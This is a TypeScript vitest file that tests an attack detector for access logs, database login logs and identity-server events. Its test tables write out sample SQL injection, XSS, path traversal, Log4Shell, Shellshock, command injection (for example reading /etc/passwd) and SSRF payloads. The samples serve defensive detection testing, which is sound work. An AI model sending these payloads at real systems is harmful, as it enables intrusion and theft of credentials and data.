import { describe, expect, it } from 'vitest';
import { parseRange } from '@/core/net/cidr';
import { ATTACK_STAGES, ATTACK_TYPES, DEFAULT_LIMITS, KEPT_SOURCES, attackTypeOf, decoded, detectAttacks, detectDatabaseLogins, detectIdentity, findingOf, isLoginPath, limitsWithin, loginEvents, peakOf, reaches, shownPath, suspectsOf } from '@/core/security/attacks';
import type { AttackType, DetectInput, LoginEvent } from '@/core/security/attacks';
import { isSecurityCheck } from '@/core/security/checks';
import type { AccessHit } from '@/core/web/access-log';
import type { ZitadelEvent } from '@/core/zitadel/events';

const NOW = Date.UTC(2026, 11, 24, 12, 0, 0);
const CHROME = 'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36';
const GOOGLEBOT = 'Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)';
const CLIENT = '203.0.113.7';

const hit = (over: Partial<AccessHit> = {}): AccessHit => ({ at: NOW, ip: CLIENT, method: 'GET', path: '/', status: 200, bytes: 500, ms: 5, agent: CHROME, referer: '', host: 'shop.example.com', ...over });
const many = (count: number, make: (index: number) => Partial<AccessHit>) => Array.from({ length: count }, (_, index) => hit({ at: NOW + index * 100, ...make(index) }));
const detect = (hits: AccessHit[], over: Partial<DetectInput> = {}) => detectAttacks({ hits, limits: DEFAULT_LIMITS, allow: [], markers: [], ...over });
const of = (hits: AccessHit[], type: AttackType, over: Partial<DetectInput> = {}) => detect(hits, over).find((item) => item.type === type);
const typeOf = (path: string, over: Partial<AccessHit> = {}) => attackTypeOf(hit({ path, ...over }));

describe('recognising one request', () => {
  it.each<[AttackType, string]>([
    ['sqli', '/p?id=1+UNION+SELECT+username,password+FROM+users'],
    ['sqli', '/p?id=1%27%20OR%20%271%27=%271'],
    ['sqli', '/p?id=1%2527%2520or%25201=1'],
    ['sqli', '/p?id=1;DROP%20TABLE%20users'],
    ['sqli', "/p?id=1'+AND+SLEEP(5)--"],
    ['sqli', '/p?id=1%0aunion%0aselect%0a1,2,3'],
    ['sqli', "/login?u=%27+or+%27%27=%27"],
    ['xss', '/s?q=<script>alert(1)</script>'],
    ['xss', '/s?q=%3Cimg%20src%3Dx%20onerror%3Dalert(1)%3E'],
    ['traversal', '/download?file=../../../etc/passwd'],
    ['traversal', '/static/%2e%2e%2f%2e%2e%2fsecret'],
    ['traversal', '/a/%252e%252e%252f%252e%252e%252fsecret'],
    ['command', '/?x=${jndi:ldap://example.com/a}'],
    ['command', '/ping?host=127.0.0.1;cat%20/etc/passwd'],
    ['command', '/?q=$(whoami)'],
    ['ssrf', '/fetch?url=http://169.254.169.254/latest/meta-data/'],
    ['ssrf', '/fetch?url=gopher://example.com:6379/_INFO'],
    ['secrets', '/.env'],
    ['secrets', '/api/.env.production'],
    ['secrets', '/.git/config'],
    ['secrets', '/backup.tar.gz'],
    ['admin', '/wp-login.php'],
    ['admin', '/phpMyAdmin/index.php'],
    ['admin', '/actuator/health'],
    ['admin', '/ecp/default.aspx'],
  ])('%s: %s', (type, path) => {
    expect(typeOf(path)).toBe(type);
  });

  it.each([
    '/',
    '',
    '/health',
    '/robots.txt',
    '/sitemap.xml.gz',
    '/.well-known/security.txt',
    '/assets/app.3f9a.js',
    '/search?q=select+shoes',
    '/search?q=union+station+hotels',
    "/search?q=o'brien+and+sons",
    '/search?q=rock+%26+roll',
    '/search?q=how+to+select+a+gift+from+the+catalogue',
    '/search?q=top+10+and+things+like+that',
    '/products?page=2&id=5',
    '/shop?sort=price&cat=shoes',
    '/collect?v=1&sh=1080',
    '/settings/credentials',
    '/docs/environment',
    `/search?q=${'a'.repeat(5000)}`,
    '/bad%zz%',
  ])('leaves %j alone', (path) => {
    expect(typeOf(path)).toBeNull();
  });

  it('reads the agent and the referer for command strings only', () => {
    expect(typeOf('/', { agent: '() { :;}; /bin/bash -c id' })).toBe('command');
    expect(typeOf('/', { referer: '${jndi:ldap://example.com/a}' })).toBe('command');
    expect(typeOf('/', { referer: 'https://shop.example.com/list?page=2&id=7' })).toBeNull();
  });

  it.each([
    ['TRACE', '/', 'protocol'],
    ['PROPFIND', '/', 'protocol'],
    ['', '\\x16\\x03\\x01', 'protocol'],
    ['OPTIONS', '/api', null],
    ['HEAD', '/', null],
  ])('%j %j is %s', (method, path, expected) => {
    expect(typeOf(path, { method })).toBe(expected);
  });

  it('decodes twice and no further, keeping broken escapes', () => {
    expect([decoded('%2541+b'), decoded('%252541'), decoded('%zz%c0')]).toEqual(['A b', '%41', '%zz\u00c0']);
  });

  it.each(['/login', '/users/sign_in', '/api/auth/callback', '/oauth2/token', '/wp-login.php', '/api/sessions'])('%s signs someone in', (path) => {
    expect(isLoginPath(path)).toBe(true);
  });

  it.each(['/', '/authors/7', '/blog/tokenizer', '/orders?next=/login'])('%s does not', (path) => {
    expect(isLoginPath(path)).toBe(false);
  });
});

describe('limits and helpers', () => {
  it('counts the busiest minute and asks for a burst or a great volume', () => {
    const minutes = (count: number, gap: number) => Array.from({ length: count }, (_, index) => index * gap);
    expect(peakOf([0, 59_999, 60_000])).toBe(2);
    expect(peakOf([])).toBe(0);
    expect([reaches(minutes(20, 1000), 20), reaches(minutes(19, 1000), 20), reaches(minutes(20, 3_600_000), 20), reaches(minutes(100, 3_600_000), 20)]).toEqual([true, false, false, true]);
  });

  it('lowers the counting limits for a short window, never the rate', () => {
    expect(limitsWithin(DEFAULT_LIMITS, 60_000)).toEqual({ ...DEFAULT_LIMITS, loginFailures: 5, spreadFailures: 10, missingRoutes: 5 });
    expect(limitsWithin(DEFAULT_LIMITS, 86_400_000)).toEqual(DEFAULT_LIMITS);
  });

  it('masks secrets and cuts long paths', () => {
    expect(shownPath('/cb?code=abc123&page=2')).toBe('/cb?code=…&page=2');
    expect(shownPath(`/${'x'.repeat(500)}`)).toHaveLength(160);
  });

  it('gives every type and stage a check that exists', () => {
    for (const type of ATTACK_TYPES) for (const stage of ATTACK_STAGES) expect(isSecurityCheck(findingOf(type, stage)), `${type} ${stage}`).toBe(true);
    expect(findingOf('sqli', 'breach')).toBe('security.attack.breach');
    expect(findingOf('secrets', 'attempt')).toBe('security.attack.probe');
  });
});

describe('readings from an access log', () => {
  const home = many(5, () => ({ bytes: 5000 }));

  it('reports nothing for ordinary traffic, health checks and a search bot', () => {
    const traffic = [...many(100, (i) => ({ path: `/products/${i}`, bytes: 1000 + i })), ...many(100, () => ({ ip: '10.0.0.5', path: '/health', agent: 'kube-probe/1.31' })), ...many(300, (i) => ({ ip: '198.51.100.9', path: `/p/${i}`, agent: GOOGLEBOT, at: NOW + i * 1000 }))];
    expect(detect(traffic)).toEqual([]);
    expect(detect([])).toEqual([]);
  });

  it('drops trusted addresses, IPv6 included, and its own marker', () => {
    const hits = [hit({ path: '/.env', status: 404 }), hit({ path: '/.env', status: 404, ip: '2001:db8::7' }), hit({ path: '/.env', status: 404, ip: '198.51.100.1', agent: 'demo-check/1' })];
    expect(detect(hits, { allow: [parseRange('203.0.113.0/24')!, parseRange('2001:db8::/32')!], markers: ['demo-check'] })).toEqual([]);
  });

  it('calls a few refused probes an attempt and a burst a warning', () => {
    const probe = (count: number) => of(many(count, () => ({ path: '/.env', status: 404, ip: '2001:db8::7' })), 'secrets');
    expect(probe(3)).toMatchObject({ stage: 'attempt', severity: 'INFO', requests: 3, addresses: 1, answers: { ok: 0, redirect: 0, refused: 3, failed: 0 } });
    expect(probe(20)).toMatchObject({ severity: 'WARN', peakPerMinute: 20 });
  });

  it('calls a private file that was given out a breach', () => {
    expect(of([...home, hit({ path: '/.env', bytes: 312 })], 'secrets')).toMatchObject({ stage: 'breach', severity: 'CRIT', detail: { answeredRequests: 1, answeredPath: '/.env' } });
  });

  it.each([
    ['the home page again', { bytes: 5000 }],
    ['a HEAD answer', { method: 'HEAD', bytes: 312 }],
    ['an empty body', { bytes: 0 }],
    ['an unknown size', { bytes: null }],
    ['a redirect', { status: 302, bytes: 312 }],
  ])('does not call %s a breach', (_, over) => {
    expect(of([...home, hit({ path: '/.env', ...over })], 'secrets')?.stage).toBe('attempt');
  });

  it('calls an answered traversal answered, also when it goes through the root path', () => {
    expect(of([...home, hit({ path: '/download?file=../../etc/passwd', bytes: 1874 })], 'traversal')).toMatchObject({ stage: 'answered', severity: 'CRIT' });
    expect(of([...home, hit({ path: '/?page=../../../etc/passwd', bytes: 1874 })], 'traversal')).toMatchObject({ stage: 'answered', severity: 'CRIT' });
  });

  it('flags injection that made the server fail', () => {
    expect(of([hit({ path: "/p?id=1'+or+1=1", status: 500 })], 'sqli')).toMatchObject({ stage: 'answered', severity: 'WARN', detail: { failing: 1 } });
  });

  it('ignores admin pages that all answer, and reports refused ones', () => {
    expect(detect(many(50, () => ({ path: '/wp-admin/index.php' })))).toEqual([]);
    expect(of([hit({ path: '/wp-admin/', status: 404 })], 'admin')).toMatchObject({ stage: 'attempt', severity: 'INFO' });
  });

  it('names a scanning tool, but not an ordinary HTTP library', () => {
    expect(of([hit({ agent: 'sqlmap/1.8 (https://sqlmap.org)' })], 'scanner')).toMatchObject({ severity: 'INFO', detail: { tool: 'sqlmap' } });
    expect(of([hit({ agent: 'python-httpx/0.27.0' })], 'scanner')).toBeUndefined();
  });

  it('sees a search for hidden addresses from a public address only', () => {
    const missing = (ip: string, count: number) => many(count, (i) => ({ ip, path: `/x${i}`, status: 404 }));
    expect(of(missing(CLIENT, 25), 'discovery')).toMatchObject({ severity: 'INFO', requests: 25 });
    expect(of(missing(CLIENT, 24), 'discovery')).toBeUndefined();
    expect(of(missing('10.0.0.3', 25), 'discovery')).toBeUndefined();
    expect(of(many(60, () => ({ path: '/favicon.ico', status: 404 })), 'discovery')).toBeUndefined();
  });

  const tries = (count: number, over: Partial<AccessHit> = {}) => many(count, () => ({ method: 'POST', path: '/login', status: 401, ...over }));

  it('sees password guessing at the limit', () => {
    expect(of(tries(20), 'bruteforce')).toMatchObject({ stage: 'attempt', severity: 'WARN', requests: 20, routes: [{ method: 'POST', path: '/login', requests: 20, answered: 0 }] });
    expect(of(tries(19), 'bruteforce')).toBeUndefined();
    expect(of(tries(20, { method: 'OPTIONS' }), 'bruteforce')).toBeUndefined();
  });

  it('calls a sign-in that works after the failures a breach', () => {
    const through = hit({ method: 'POST', path: '/login', status: 302, at: NOW + 3000 });
    expect(of([...tries(25), through], 'bruteforce')).toMatchObject({ stage: 'breach', severity: 'CRIT', detail: { address: CLIENT, answeredPath: '/login', failures: 25 } });
    expect(of([hit({ method: 'POST', path: '/login', at: NOW - 1000 }), ...tries(25)], 'bruteforce')?.stage).toBe('attempt');
  });

  it('keeps the breach when the guessing goes on after the hit', () => {
    const through = hit({ method: 'POST', path: '/login', status: 200, at: NOW + 3000 });
    const later = many(10, (i) => ({ method: 'POST', path: '/login', status: 401, at: NOW + 120_000 + i * 1000 }));
    expect(of([...tries(25), through, ...later], 'bruteforce')?.stage).toBe('breach');
  });

  it('does not take a balancer for one attacker', () => {
    expect(of(tries(100, { ip: '10.0.0.2' }), 'bruteforce')).toBeUndefined();
  });

  it('sees a few tries each from many addresses', () => {
    const spread = many(60, (i) => ({ method: 'POST', path: '/login', status: 401, ip: `198.51.100.${(i % 15) + 1}` }));
    expect(of(spread, 'stuffing')).toMatchObject({ severity: 'WARN', addresses: 15, detail: { failures: 60 } });
    expect(of(spread.slice(0, 59), 'stuffing')).toBeUndefined();
  });

  it('sees a flood, and a strained server', () => {
    const flood = many(600, (i) => ({ at: NOW + i * 50 }));
    expect(of(flood, 'flood')).toMatchObject({ stage: 'attempt', severity: 'WARN', peakPerMinute: 600 });
    expect(of(flood.slice(1), 'flood')).toBeUndefined();
    expect(of([...flood, ...many(40, () => ({ ip: '198.51.100.3', status: 503 }))], 'flood')).toMatchObject({ stage: 'answered', severity: 'CRIT', detail: { failingShare: 6.3 } });
    expect(of(flood.map((item) => ({ ...item, ip: '10.0.0.4' })), 'flood')).toBeUndefined();
  });

  it('reports bots only when they are many and most of the traffic', () => {
    const scripts = (count: number) => many(count, () => ({ agent: 'curl/8.5.0', at: NOW }));
    const people = (count: number) => many(count, (i) => ({ ip: '198.51.100.2', at: NOW + i * 1000 }));
    expect(of(scripts(200), 'bots')).toMatchObject({ severity: 'INFO', detail: { share: 100 } });
    expect(of(scripts(199), 'bots')).toBeUndefined();
    expect(of([...scripts(200), ...people(201)], 'bots')).toBeUndefined();
    expect(of(scripts(200), 'bots', { programs: true })).toBeUndefined();
  });

  it('keeps only the busiest sources but counts them all', () => {
    const reading = of(many(40, (i) => ({ path: '/.env', status: 404, ip: `192.0.2.${i + 1}` })), 'secrets');
    expect([reading?.addresses, reading?.sources.length]).toEqual([40, KEPT_SOURCES]);
  });
});

describe('refused sign-ins at the data server', () => {
  const line = (kind: string, text: string) => loginEvents(kind, [{ at: NOW, text }]);

  it.each<[string, string, Partial<LoginEvent>]>([
    ['postgres', '2026-12-24 12:00:00.100 UTC [41] host=203.0.113.5 FATAL:  password authentication failed for user "app"', { user: 'app', address: '203.0.113.5', ok: false }],
    ['postgres', 'FATAL:  no pg_hba.conf entry for host "2001:db8::5", user "app", database "shop", no encryption', { user: 'app', address: '2001:db8::5', ok: false }],
    ['postgres', 'host=198.51.100.5 FATAL:  role "admin" does not exist', { user: 'admin', address: '198.51.100.5', ok: false }],
    ['postgres', 'host=198.51.100.5 LOG:  connection authorized: user=app database=shop', { user: 'app', address: '198.51.100.5', ok: true }],
    ['clickhouse', '<Error> TCPHandler: Code: 516. DB::Exception: default: Authentication failed: password is incorrect, from [::ffff:192.0.2.8]:50000', { user: 'default', address: '192.0.2.8', ok: false }],
    ['nats', '[1] 2026/12/24 12:00:00.000 [ERR] 203.0.113.6:51000 - cid:9 - authentication error', { address: '203.0.113.6', ok: false }],
    ['nats', '[ERR] [2001:db8::6]:51000 - cid:9 - authorization violation - user "svc"', { user: 'svc', address: '2001:db8::6', ok: false }],
  ])('reads a %s line', (kind, text, expected) => {
    expect(line(kind, text)).toEqual([expect.objectContaining(expected)]);
  });

  it.each([
    ['postgres', 'LOG:  checkpoint complete'],
    ['postgres', 'ERROR:  role "report" does not exist'],
    ['clickhouse', '<Information> executeQuery: SELECT 1'],
    ['nats', '[INF] Server is ready'],
    ['redis', 'authentication error'],
  ])('ignores a %s line: %s', (kind, text) => {
    expect(line(kind, text)).toEqual([]);
  });

  it('takes no address from the process id of a line that names none', () => {
    expect(line('postgres', '2026-12-24 12:00:00.100 UTC [4123] FATAL:  password authentication failed for user "app"')[0].address).toBeNull();
  });

  const failed = (count: number, address: string | null) => Array.from({ length: count }, (_, i): LoginEvent => ({ at: NOW + i * 100, user: 'app', address, ok: false }));
  const success: LoginEvent = { at: NOW + 10_000, user: 'app', address: '203.0.113.5', ok: true };

  it('grades inside, outside, success and trust', () => {
    expect(detectDatabaseLogins(failed(19, '10.0.0.8'), DEFAULT_LIMITS, [])).toBeNull();
    expect(detectDatabaseLogins(failed(20, '10.0.0.8'), DEFAULT_LIMITS, [])).toMatchObject({ stage: 'attempt', severity: 'WARN', detail: { outside: false, user: 'app', users: 1 } });
    expect(detectDatabaseLogins(failed(20, '203.0.113.5'), DEFAULT_LIMITS, [])).toMatchObject({ severity: 'CRIT' });
    expect(detectDatabaseLogins([...failed(20, '203.0.113.5'), success], DEFAULT_LIMITS, [])).toMatchObject({ stage: 'breach', severity: 'CRIT', detail: { address: '203.0.113.5', failures: 20 } });
    expect(detectDatabaseLogins(failed(20, '203.0.113.5'), DEFAULT_LIMITS, [parseRange('203.0.113.5')!])).toBeNull();
  });

  it('remembers who guessed before, so a sign-in that comes later is still a break-in', () => {
    const source = (address: string, requests: number, lastAt = NOW) => ({ address, requests, agent: '', firstAt: NOW - 60_000, lastAt });
    const campaigns = [
      { sources: [source('203.0.113.5', 40), source('198.51.100.7', 3)], routes: [] },
      { sources: [source('203.0.113.5', 25), source('192.0.2.9', 90, NOW - 7_200_000)], routes: [] },
    ];
    const suspects = suspectsOf(campaigns, DEFAULT_LIMITS, NOW - 3_600_000);
    expect([...suspects].map(([address, item]) => [address, item.failures])).toEqual([['203.0.113.5', 40]]);
    expect(detectDatabaseLogins([success], DEFAULT_LIMITS, [], suspects)).toMatchObject({ stage: 'breach', severity: 'CRIT', requests: 1, detail: { address: '203.0.113.5', user: 'app', failures: 40 } });
    expect(detectDatabaseLogins([...failed(2, '203.0.113.5'), success], DEFAULT_LIMITS, [], suspects)).toMatchObject({ detail: { failures: 42 } });
    expect(detectDatabaseLogins([{ ...success, address: '198.51.100.7' }], DEFAULT_LIMITS, [], suspects)).toBeNull();
    expect(detectDatabaseLogins([success], DEFAULT_LIMITS, [parseRange('203.0.113.5')!], suspects)).toBeNull();
    const entered: ZitadelEvent = { at: NOW + 10_000, type: 'user.human.password.check.succeeded', label: '', aggregateType: 'user', aggregateId: 'u9', owner: 'o', editorId: 'u9', editorName: 'Wizard', sequence: 5, payload: { ip: '203.0.113.5' } } as ZitadelEvent;
    expect(detectIdentity([entered], DEFAULT_LIMITS, [], suspects)).toEqual([expect.objectContaining({ type: 'identity', stage: 'breach', severity: 'CRIT' })]);
    expect(detectIdentity([entered], DEFAULT_LIMITS, [])).toEqual([]);
  });
});

describe('the sign-in server', () => {
  const event = (type: string, over: Partial<ZitadelEvent> = {}): ZitadelEvent => ({ at: NOW, type, label: '', aggregateType: 'user', aggregateId: 'u1', owner: 'o', editorId: 'e1', editorName: 'Editor', sequence: 1, payload: null, ...over });
  const fails = Array.from({ length: 20 }, (_, i) => event('user.human.password.check.failed', { at: NOW + i, payload: { ip: '203.0.113.5' } }));
  const ok = event('user.human.password.check.succeeded', { at: NOW + 100 });

  it('reports many failed checks, and a success after them as a breach', () => {
    expect(detectIdentity(fails, DEFAULT_LIMITS, [])).toEqual([expect.objectContaining({ type: 'identity', stage: 'attempt', severity: 'WARN', addresses: 1 })]);
    expect(detectIdentity([...fails, ok], DEFAULT_LIMITS, [])[0]).toMatchObject({ stage: 'breach', severity: 'CRIT' });
    expect(detectIdentity([...fails, { ...ok, aggregateId: 'u2' }], DEFAULT_LIMITS, [])[0].stage).toBe('attempt');
    expect(detectIdentity(fails.slice(1), DEFAULT_LIMITS, [])).toEqual([]);
  });

  it.each([
    ['instance.member.added', null, 'CRIT'],
    ['user.impersonated', null, 'WARN'],
    ['org.member.changed', { roles: ['ORG_OWNER'] }, 'WARN'],
  ])('reports %s', (type, payload, severity) => {
    expect(detectIdentity([event(type, { payload })], DEFAULT_LIMITS, [])).toEqual([expect.objectContaining({ type: 'privilege', severity })]);
  });

  it('leaves a harmless role alone', () => {
    expect(detectIdentity([event('org.member.added', { payload: { roles: ['ORG_PROJECT_CREATOR'] } })], DEFAULT_LIMITS, [])).toEqual([]);
  });

  it('reports a changed security policy, as the hint of the type says', () => {
    expect(detectIdentity([event('instance.policy.login.changed')], DEFAULT_LIMITS, []).map((item) => item.type)).toEqual(['privilege']);
  });
});
